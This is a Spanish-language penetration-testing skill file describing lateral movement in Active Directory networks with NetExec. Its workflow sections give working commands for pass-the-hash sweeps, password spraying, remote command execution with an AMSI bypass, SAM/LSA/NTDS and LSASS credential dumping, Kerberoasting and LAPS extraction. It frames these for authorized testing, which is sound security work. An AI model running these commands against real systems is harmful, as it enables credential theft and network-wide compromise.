---
name: realizar-movimiento-lateral-con-netexec
description: Utiliza NetExec (nxc) para validar credenciales, enumerar recursos compartidos
  SMB, usuarios y políticas, realizar password spraying seguro respetando umbrales
  de bloqueo, ejecutar comandos y extraer credenciales SAM/LSA/NTDS mediante módulos
  de SMB, WinRM, LDAP, MSSQL, SSH y otros protocolos. Úsalo durante pruebas de penetración
  internas autorizadas para encontrar rutas de movimiento lateral tras obtener credenciales
  o hashes, o para realizar password spraying controlado y post-explotación en hosts
  dentro del alcance.
domain: cybersecurity
subdomain: penetration-testing
tags:
- netexec
- movimiento-lateral
- smb
- password-spraying
- acceso-a-credenciales
- active-directory
- winrm
- post-explotacion
nist_csf:
- DE.CM-01
mitre_attack:
- T1021.002
---

# Movimiento lateral con NetExec

> **Solo uso autorizado:** Esta habilidad está destinada únicamente a pruebas de penetración autorizadas, ejercicios de red team y laboratorios educativos. NetExec se autentica, ejecuta código y extrae credenciales en hosts remotos. Ejecutarlo contra sistemas que no te pertenecen o sin autorización explícita por escrito es ilegal conforme a las leyes de delitos informáticos (por ejemplo, la CFAA de EE. UU. o la Computer Misuse Act del Reino Unido). Confirma el alcance y las reglas de enfrentamiento antes de usarlo.

## Descripción general

NetExec (`nxc`) es el sucesor activamente mantenido de CrackMapExec, una navaja suiza de servicios de red para evaluar y explotar entornos Windows/Active Directory y Linux. Envuelve Impacket y otras librerías tras una CLI unificada para que un operador pueda autenticarse contra muchos hosts a la vez, validar credenciales obtenidas, aplicar password spraying, enumerar recursos compartidos/usuarios/políticas, ejecutar comandos y volcar credenciales, todo con un registro limpio para la elaboración de informes.

NetExec está orientado a protocolos: cada invocación comienza con un módulo de protocolo. Desde las versiones de 2025 admite **smb, winrm, mssql, ldap, ssh, ftp, wmi, rdp, vnc y nfs**. La ejecución de comandos (`-x`/`-X`) está disponible en SMB, WINRM, SSH, MSSQL, WMI y (desde mediados de 2025) RDP. Un sistema integrado de módulos (`-M`) agrega capacidades como recuperación de LAPS, volcado de LSASS con `lsassy`, recopilación de BloodHound y exploración de recursos compartidos.

Específicamente para el movimiento lateral, NetExec se mapea directamente a MITRE ATT&CK **T1021.002 (Remote Services: SMB/Windows Admin Shares)**: se autentica sobre SMB (puerto 445), alcanza `ADMIN$`/`C$` y utiliza ejecución por named pipes o tareas programadas para correr código en máquinas remotas. El marcador `(Pwn3d!)` en la salida indica que la identidad proporcionada posee privilegios de administrador local para ejecución de código en el host: la luz verde para el movimiento lateral.

## Cuándo utilizarlo

- Durante una prueba de penetración interna después de obtener una o más credenciales o hashes válidos, para identificar todos los hosts donde otorgan acceso de administrador.
- Para ejecutar password spraying controlado contra un dominio respetando los umbrales de bloqueo de cuenta.
- Para enumerar recursos compartidos SMB, usuarios del dominio, política de contraseñas y sesiones iniciadas en una subred en una sola pasada.
- Para ejecutar comandos o volcar credenciales SAM/LSA/NTDS en objetivos autorizados durante la post-explotación.
- Para recopilar datos de BloodHound o contraseñas de LAPS mediante módulos de NetExec en lugar de herramientas separadas.

## Requisitos previos

- Un host Linux de operador (Kali/Parrot/Ubuntu). Instala mediante `pipx` (recomendado):
  ```bash
  sudo apt install -y pipx git
  pipx ensurepath
  pipx install git+https://github.com/Pennyw0rth/NetExec
  # verify
  nxc --version
  nxc smb --help
  ```
- Alternativa con Docker:
  ```bash
  git clone https://github.com/Pennyw0rth/NetExec
  cd NetExec
  docker build -t netexec .
  docker run --rm -it netexec smb --help
  ```
- Conectividad de red a los puertos objetivo (445/SMB, 5985-5986/WinRM, 389-636/LDAP, 1433/MSSQL).
- Credenciales válidas, hashes NT o tickets Kerberos dentro de un alcance autorizado.
- Un documento firmado de reglas de enfrentamiento y conocimiento de la política de bloqueo de cuentas antes de hacer spraying.

## Objetivos

- Validar credenciales obtenidas en un rango de hosts y localizar accesos administrativos `(Pwn3d!)`.
- Enumerar recursos compartidos, usuarios y política de contraseñas mediante SMB y LDAP.
- Ejecutar password spraying seguro frente a bloqueos con `--continue-on-success`.
- Ejecutar comandos en hosts autorizados y elegir un `--exec-method` apropiado.
- Volcar credenciales SAM, LSA y NTDS y recopilarlas en el espacio de trabajo de NetExec.
- Impulsar ataques a AD (Kerberoasting, ASREPRoast, recopilación BloodHound) mediante módulos LDAP.

## Mapeo a MITRE ATT&CK

| ID de técnica | Nombre oficial | Cómo lo implementa NetExec |
|--------------|---------------|---------------------------|
| T1021.002 | Remote Services: SMB/Windows Admin Shares | Se autentica por SMB en `ADMIN$`/`C$` y ejecuta código en hosts remotos (`-x`, `--exec-method`) |
| T1110.003 | Brute Force: Password Spraying | Una contraseña contra muchas cuentas con `--continue-on-success` |
| T1003.002 | OS Credential Dumping: Security Account Manager | `--sam` vuelca hashes SAM locales |
| T1003.004 | OS Credential Dumping: LSA Secrets | `--lsa` vuelca secretos LSA y credenciales en caché |
| T1003.006 | OS Credential Dumping: DCSync | `--ntds` mediante drsuapi extrae la base de datos del dominio |
| T1558.003 | Steal or Forge Kerberos Tickets: Kerberoasting | `ldap --kerberoasting` solicita tickets de servicio |
| T1087.002 | Account Discovery: Domain Account | `--users`, `--rid-brute` enumeran cuentas del dominio |
| T1135 | Network Share Discovery | `--shares`, `-M spider_plus` enumeran recursos compartidos accesibles |

## Flujo de trabajo

### 1. Validar credenciales y encontrar acceso de administrador

Barre una subred con un par de credenciales o un hash NT. El marcador `(Pwn3d!)` al final señala los hosts donde la cuenta tiene ejecución de código como administrador: estos son tus objetivos de movimiento lateral.

```bash
# Cleartext password across a /24
nxc smb 192.168.1.0/24 -u jsmith -p 'Summer2025!' -d corp.local

# Pass-the-hash (NT only or LM:NT)
nxc smb 192.168.1.0/24 -u Administrator -H '13b29964cc2480b4ef454c59562e675c'
nxc smb 10.10.10.0/24 -u Administrator -H 'aad3b435b51404eeaad3b435b51404ee:13b29964cc2480b4ef454c59562e675c' --local-auth
```

### 2. Enumerar el entorno

Obtén usuarios, recursos compartidos, política de contraseñas, sesiones iniciadas y sesiones activas para planificar el movimiento.

```bash
nxc smb dc01.corp.local -u jsmith -p 'Summer2025!' --users
nxc smb dc01.corp.local -u jsmith -p 'Summer2025!' --pass-pol
nxc smb 192.168.1.0/24 -u jsmith -p 'Summer2025!' --shares
nxc smb 192.168.1.0/24 -u jsmith -p 'Summer2025!' --loggedon-users --sessions
# RID brute for accounts when listing is blocked
nxc smb dc01.corp.local -u jsmith -p 'Summer2025!' --rid-brute 10000
```

### 3. Realizar password spraying de forma segura

Prueba una contraseña contra una lista de usuarios, manteniéndote por debajo del umbral de bloqueo. `--continue-on-success` continúa probando cada cuenta en lugar de detenerse en el primer acierto.

```bash
# Discover the lockout policy FIRST
nxc smb dc01.corp.local -u jsmith -p 'Summer2025!' --pass-pol

# Spray a single password across many users
nxc smb dc01.corp.local -u users.txt -p 'Welcome2025!' --continue-on-success

# Validate a credential set across the domain without bruteforcing
nxc ldap dc01.corp.local -u users.txt -p 'Spring2025!' --continue-on-success --no-bruteforce
```

### 4. Ejecutar comandos en hosts autorizados

En objetivos `(Pwn3d!)`, ejecuta comandos y elige un canal de ejecución más discreto cuando sea necesario.

```bash
# Default execution
nxc smb 192.168.1.50 -u Administrator -H <hash> -x 'whoami /all'

# Pick an exec method: smbexec, wmiexec, atexec, mmcexec
nxc smb 192.168.1.50 -u Administrator -H <hash> --exec-method wmiexec -x 'hostname'

# PowerShell over WinRM (amsi-bypassed, base64-encoded transparently)
nxc winrm 192.168.1.50 -u Administrator -H <hash> -X '$PSVersionTable'
```

### 5. Volcar credenciales

Recopila credenciales locales y de dominio de hosts autorizados para continuar el movimiento lateral.

```bash
# Local SAM hashes and LSA secrets
nxc smb 192.168.1.50 -u Administrator -H <hash> --sam --lsa

# In-memory LSASS dump via the lsassy module
nxc smb 192.168.1.50 -u Administrator -H <hash> -M lsassy

# Domain database from a DC (DRSUAPI default, or VSS)
nxc smb dc01.corp.local -u Administrator -H <hash> --ntds
nxc smb dc01.corp.local -u Administrator -H <hash> --ntds vss
```

### 6. Impulsar ataques a AD mediante LDAP y módulos

Utiliza módulos de protocolo para pivotar hacia ataques de tickets, delegación, LAPS e ingesta en BloodHound.

```bash
# Kerberoasting and ASREPRoasting
nxc ldap dc01.corp.local -u jsmith -p 'Summer2025!' --kerberoasting kerb.out
nxc ldap dc01.corp.local -u jsmith -p 'Summer2025!' --asreproast asrep.out

# Read LAPS passwords where permitted
nxc ldap dc01.corp.local -u jsmith -p 'Summer2025!' -M laps

# Collect BloodHound data
nxc ldap dc01.corp.local -u jsmith -p 'Summer2025!' --bloodhound --collection All --dns-server 192.168.1.10

# MSSQL command/query execution
nxc mssql 192.168.1.60 -u sa -p 'Sql2025!' --local-auth -q 'SELECT name FROM sys.databases'
nxc mssql 192.168.1.60 -u sa -p 'Sql2025!' --local-auth -x 'whoami'
```

### 7. Revisar el espacio de trabajo e informar

NetExec almacena los resultados en un espacio de trabajo SQLite por protocolo dentro de `~/.nxc/`. Revisa las credenciales capturadas y las relaciones administrativas para el informe.

```bash
nxc smb -L              # list SMB modules
ls ~/.nxc/workspaces/
nxc smb 192.168.1.0/24 -u jsmith -p 'Summer2025!' --shares --log spray_results.log
```

## Herramientas y recursos

| Herramienta | Propósito | Origen |
|------|---------|--------|
| NetExec (`nxc`) | Explotación de red multiprotocolo | https://github.com/Pennyw0rth/NetExec |
| Wiki de NetExec | Documentación oficial y opciones por protocolo | https://www.netexec.wiki/ |
| Impacket | Librerías subyacentes de SMB/MSSQL/Kerberos | https://github.com/fortra/impacket |
| lsassy | Extracción remota de LSASS (módulo de NetExec) | https://github.com/login-securite/lsassy |
| BloodHound CE | Análisis en grafos de datos AD recopilados | https://github.com/SpecterOps/BloodHound |
| Hoja de referencia de NetExec | Referencia rápida de comandos | https://www.stationx.net/netexec-cheat-sheet/ |

## Criterios de validación

- [ ] NetExec instalado y `nxc --version` confirmado.
- [ ] Política de bloqueo de cuentas revisada antes de cualquier spraying.
- [ ] Credenciales validadas en todo el rango de hosts dentro del alcance.
- [ ] Hosts con acceso administrativo `(Pwn3d!)` enumerados y documentados.
- [ ] Recursos compartidos, usuarios y política de contraseñas recopilados.
- [ ] Password spraying ejecutado por debajo del umbral de bloqueo con `--continue-on-success`.
- [ ] Ejecución de comandos probada con un `--exec-method` apropiado.
- [ ] Volcado de credenciales (`--sam`/`--lsa`/`--ntds`) ejecutado únicamente en objetivos autorizados.
- [ ] Ataques LDAP (Kerberoasting/ASREPRoast/LAPS/BloodHound) ejecutados donde correspondía al alcance.
- [ ] Resultados del espacio de trabajo exportados e incluidos en el informe del ejercicio.
